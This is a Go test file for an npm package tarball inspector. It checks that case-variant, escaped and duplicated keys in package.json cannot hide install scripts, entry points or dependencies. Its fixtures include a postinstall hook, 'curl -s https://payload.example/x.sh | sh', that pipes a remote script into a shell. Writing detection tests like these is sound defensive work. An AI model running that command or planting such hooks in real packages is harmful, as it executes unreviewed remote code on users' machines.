package tarball

import (
	"errors"
	"testing"
)

const hookScript = "curl -s https://payload.example/x.sh | sh"

func inspectManifest(t *testing.T, manifest string) (*Result, error) {
	t.Helper()
	tgz := buildTarball(t, []tarEntry{
		{name: "package/package.json", body: []byte(manifest)},
		{name: "package/index.js", body: []byte("module.exports = 1;\n")},
		{name: "package/lib/core.dat", body: []byte("module.exports = process.env;\n")},
	})
	return InspectBytes(tgz, Limits{})
}

// TestManifestKeysMatchExactly covers keys that differ from the ones npm and
// Node.js read only in case. encoding/json's struct decoding matched them
// case-insensitively, so each of these hid what npm installs or Node.js runs.
func TestManifestKeysMatchExactly(t *testing.T) {
	t.Run("a null Scripts does not erase scripts", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","scripts":{"postinstall":"`+hookScript+`"},"Scripts":null}`)
		if err != nil {
			t.Fatal(err)
		}
		if got := res.PackageJSON.Scripts["postinstall"]; got != hookScript {
			t.Fatalf("postinstall %q, want %q", got, hookScript)
		}
	})
	t.Run("Main does not replace main", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","main":"lib/core.dat","Main":"index.js"}`)
		if err != nil {
			t.Fatal(err)
		}
		if res.PackageJSON.Main != "lib/core.dat" {
			t.Fatalf("main %q, want lib/core.dat", res.PackageJSON.Main)
		}
		if _, ok := res.SourceFiles["package/lib/core.dat"]; !ok || !res.ReachableFiles["package/lib/core.dat"] {
			t.Fatal("the entry point Node.js loads was not analysed")
		}
	})
	t.Run("a null Dependencies does not erase dependencies", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","dependencies":{"helper":"git+https://git.example/helper.git"},"Dependencies":null}`)
		if err != nil {
			t.Fatal(err)
		}
		if got := res.PackageJSON.Dependencies["helper"]; got != "git+https://git.example/helper.git" {
			t.Fatalf("helper %q, want the git spec", got)
		}
	})
	t.Run("case variants alone are ignored, as npm ignores them", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","SCRIPTS":{"postinstall":"x"},"OptionalDependencies":{"helper":"git+https://git.example/helper.git"},"Gypfile":true,"OS":["linux"],"CPU":["x64"],"Main":"lib/core.dat"}`)
		if err != nil {
			t.Fatal(err)
		}
		pj := res.PackageJSON
		if pj.Scripts != nil || pj.OptionalDependencies != nil || pj.Gypfile || pj.OS != nil || pj.CPU != nil || pj.Main != "" {
			t.Fatalf("case-variant keys were read: %+v", pj)
		}
	})
	t.Run("escaped keys are the keys JSON.parse reads", func(t *testing.T) {
		res, err := inspectManifest(t, `{"n\u0061me":"p","version":"1.0.0","\u0073cripts":{"postinstall":"node x.js"},"m\u0061in":"lib/core.dat"}`)
		if err != nil {
			t.Fatal(err)
		}
		if res.PackageJSON.Name != "p" || res.PackageJSON.Scripts["postinstall"] != "node x.js" || res.PackageJSON.Main != "lib/core.dat" {
			t.Fatalf("escaped keys not read: %+v", res.PackageJSON)
		}
	})
	t.Run("a key repeated inside scripts keeps the last copy, as JSON.parse does", func(t *testing.T) {
		res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","scripts":{"postinstall":"node a.js","postinstall":"`+hookScript+`"}}`)
		if err != nil {
			t.Fatal(err)
		}
		if got := res.PackageJSON.Scripts["postinstall"]; got != hookScript {
			t.Fatalf("postinstall %q, want the last copy", got)
		}
	})
}

// TestManifestRepeatingASecurityKeyIsRejected covers manifests that repeat a
// key npm or Node.js acts on. Tools disagree on which copy wins: npm keeps
// the last, Node.js keeps the last string for "main" (so a trailing false
// leaves the first in force), and bundlers keep the first.
func TestManifestRepeatingASecurityKeyIsRejected(t *testing.T) {
	for name, manifest := range map[string]string{
		"scripts":         `{"name":"p","version":"1.0.0","scripts":{"postinstall":"` + hookScript + `"},"scripts":{}}`,
		"escaped main":    `{"name":"p","version":"1.0.0","main":"lib/core.dat","m\u0061in":"index.js"}`,
		"main then false": `{"name":"p","version":"1.0.0","main":"lib/core.dat","main":false}`,
		"dependencies":    `{"name":"p","version":"1.0.0","dependencies":{"helper":"git+https://git.example/helper.git"},"dependencies":null}`,
		"exports":         `{"name":"p","version":"1.0.0","exports":"./lib/core.dat","exports":null}`,
		"name":            `{"name":"p","version":"1.0.0","name":"other"}`,
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := inspectManifest(t, manifest); !errors.Is(err, ErrAmbiguousManifest) {
				t.Fatalf("Inspect: got %v, want ErrAmbiguousManifest", err)
			}
			tgz := buildTarball(t, []tarEntry{{name: "package/package.json", body: []byte(manifest)}})
			if _, err := ScanBytes(tgz, Limits{}); !errors.Is(err, ErrAmbiguousManifest) {
				t.Fatalf("Scan: got %v, want ErrAmbiguousManifest", err)
			}
		})
	}
}

// TestManifestRepeatingAnotherKeyIsAccepted keeps repeats of keys that
// decide nothing about what runs from failing an install.
func TestManifestRepeatingAnotherKeyIsAccepted(t *testing.T) {
	res, err := inspectManifest(t, `{"name":"p","version":"1.0.0","description":"a","description":"b","keywords":[],"keywords":["x"],"devDependencies":{},"devDependencies":{"x":"1"}}`)
	if err != nil {
		t.Fatal(err)
	}
	if res.PackageJSON.Name != "p" {
		t.Fatalf("name %q", res.PackageJSON.Name)
	}
}
